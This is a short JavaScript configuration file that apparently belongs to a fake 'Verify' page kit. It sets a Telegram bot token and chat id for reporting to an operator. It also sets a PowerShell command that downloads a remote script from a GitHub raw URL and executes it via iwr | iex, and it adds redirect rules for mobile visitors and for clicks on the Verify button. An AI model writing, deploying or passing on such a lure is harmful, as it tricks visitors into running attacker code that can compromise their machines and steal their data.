

//Telegram Notifications Settings
var token = "bot8264202838:AAEqc0L12EFIdbx9orC3dbxNlT7TJMMszQ4"; //tgkey do not forget add before keyword bot....
var chatid = "7001602140"; // chat bot



var powershell_code=`powershell  "iwr 'https://raw.githubusercontent.com/GenaBobkovCoding/ps/refs/heads/main/hello.ps1' | iex"`;




 //Redirect URL for mobile traffic
var redirect_url_for_smartphone = 'https://google.com/'; 


//Redirect settings when user click  Verify button 
var redirect_after_verify = '2';  // 0 - no redirect, show successfull. 1 - redirect to url. 2 - show start step again
var redirect_url_for_verify_button_click = 'https://bing.com/';  // URL to redirect after verify button click